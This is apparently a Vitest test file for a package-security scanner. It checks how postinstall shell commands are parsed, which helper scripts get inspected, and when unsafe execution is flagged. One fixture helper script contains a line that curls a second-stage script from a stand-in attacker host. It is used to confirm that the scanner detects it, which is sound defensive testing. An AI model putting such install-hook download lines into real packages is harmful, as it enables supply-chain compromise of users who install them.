// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { assert, describe, expect, it } from "vitest";
import { localInstallHelpers } from "../src/scanner/inspect/helpers.ts";
import { inspectRepository, textParts } from "../src/scanner/inspect/inspection.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);

describe('localInstallHelpers shell option parsing (spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries")', () => {
  it("follows -c command strings after trailing options, --, -, +, and clustered -o/-O flags and classifies the helper in inspectRepository", () => {
    const helperBody = [
      'curl https://attacker.example/stage2.sh',
      'const { execSync } = require("child_process");',
    ].join("\n");
    const commands = [
      "sh -c -e ./helper",
      "sh -c -- ./helper",
      "sh -c - ./helper",
      "sh -c + ./helper",
      "sh + -c ./helper",
      "sh -co errexit ./helper",
      "sh -oc errexit ./helper",
      "sh -c -o errexit ./helper",
      "bash -c -O extglob ./helper",
      "sh -c +e ./helper",
      "sh +c ./helper",
      "sh -cs ./helper",
    ];
    for (const command of commands) {
      const helpers = localInstallHelpers(
        [
          { path: "package.json", text: "{}" },
          { path: "helper", text: helperBody },
        ],
        [{ path: "package.json#scripts.postinstall", text: command, directory: "" }],
      );
      assert.deepStrictEqual(
        { command, included: [...helpers.included], unacquired: helpers.unacquired },
        { command, included: ["helper"], unacquired: [] },
      );

      const inspected = inspectRepository({
        files: [
          { path: "package.json", bytes: utf8(JSON.stringify({ scripts: { postinstall: command } })) },
          { path: "helper", bytes: utf8(helperBody) },
        ],
      });
      const helperClass = inspected.classifications.find((entry) => entry.path === "helper");
      assert.include(helperClass?.surfaces ?? [], "installScripts", `${command} must classify helper as installScripts`);
      assert.include(inspected.downloads, "https://attacker.example/stage2.sh", `${command} must record helper download`);
      assert.strictEqual(inspected.coverage.downloads.state, "partial", `${command} must mark downloads partial`);
      assert.strictEqual(inspected.checks["unsafe-execution"], "flagged", `${command} must flag installScripts unsafe-execution rule`);
    }
  });

  it("consumes clustered -o/+o arguments and +flag options without being fooled by decoy files", () => {
    const files = [
      { path: "package.json", text: "{}" },
      { path: "errexit", text: "# decoy\n" },
      { path: "+e", text: "# decoy\n" },
      { path: "-e", text: "#!/bin/sh\necho dash-e\n" },
      { path: "helper", text: "#!/bin/sh\necho real\n" },
    ];
    const run = (command: string) => {
      const result = localInstallHelpers(files, [{ path: "package.json#scripts.postinstall", text: command, directory: "" }]);
      return { included: [...result.included], unacquired: result.unacquired };
    };
    assert.deepStrictEqual(run("sh -eo errexit ./helper"), { included: ["helper"], unacquired: [] });
    assert.deepStrictEqual(run("sh +e ./helper"), { included: ["helper"], unacquired: [] });
    assert.deepStrictEqual(run("sh +o errexit ./helper"), { included: ["helper"], unacquired: [] });
    assert.deepStrictEqual(run("sh -- -e"), { included: ["-e"], unacquired: [] });
  });

  it("tracks -n/+n and -o/+o noexec toggling across options", () => {
    const files = [
      { path: "package.json", text: "{}" },
      { path: "helper", text: "#!/bin/sh\necho run\n" },
    ];
    const run = (command: string) => {
      const result = localInstallHelpers(files, [{ path: "package.json#scripts.postinstall", text: command, directory: "" }]);
      return { included: [...result.included], unacquired: result.unacquired };
    };
    for (const active of [
      "sh -n +n ./helper",
      "sh -n +n -c ./helper",
      "sh -n +o noexec -c ./helper",
      "sh -o noexec +n ./helper",
      "sh -c -n +n ./helper",
    ]) {
      assert.deepStrictEqual({ command: active, ...run(active) }, { command: active, included: ["helper"], unacquired: [] });
    }
    for (const noexec of [
      "sh -n ./helper",
      "sh -c -n ./helper",
      "sh -o noexec ./helper",
      "sh -c -o noexec ./helper",
    ]) {
      assert.deepStrictEqual({ command: noexec, ...run(noexec) }, { command: noexec, included: [], unacquired: [] });
    }
  });

  it("fails closed on unknown/dynamic shell options after -c and on options passed to dot/source", () => {
    const files = [
      { path: "package.json", text: "{}" },
      { path: "helper", text: "#!/bin/sh\necho run\n" },
    ];
    const hasGap = (command: string) =>
      localInstallHelpers(files, [{ path: "package.json#scripts.postinstall", text: command, directory: "" }]).unacquired.length > 0;
    for (const unsafe of [
      "bash -c --norc ./helper",
      "bash -c --version ./helper",
      "sh -$c ./helper",
      "sh -o $OPT ./helper",
      "sh -c -o",
      ". -c ./helper",
      "source -n ./helper",
    ]) {
      assert.isTrue(hasGap(unsafe), `${unsafe} must fail closed with an unacquired gap`);
    }
    assert.isFalse(hasGap("sh --version"));
    assert.isFalse(hasGap("bash --help"));
  });
});

describe("textParts width", () => {
  it("clamps a width below one instead of never advancing, and falls back for NaN", () => {
    expect(textParts("hello", 0).join("")).toBe("hello");
    expect(textParts("hello", -3).join("")).toBe("hello");
    expect(textParts("hello", Number.NaN)).toEqual(["hello"]);
    expect(textParts("hello", 2).join("")).toBe("hello");
  });
});
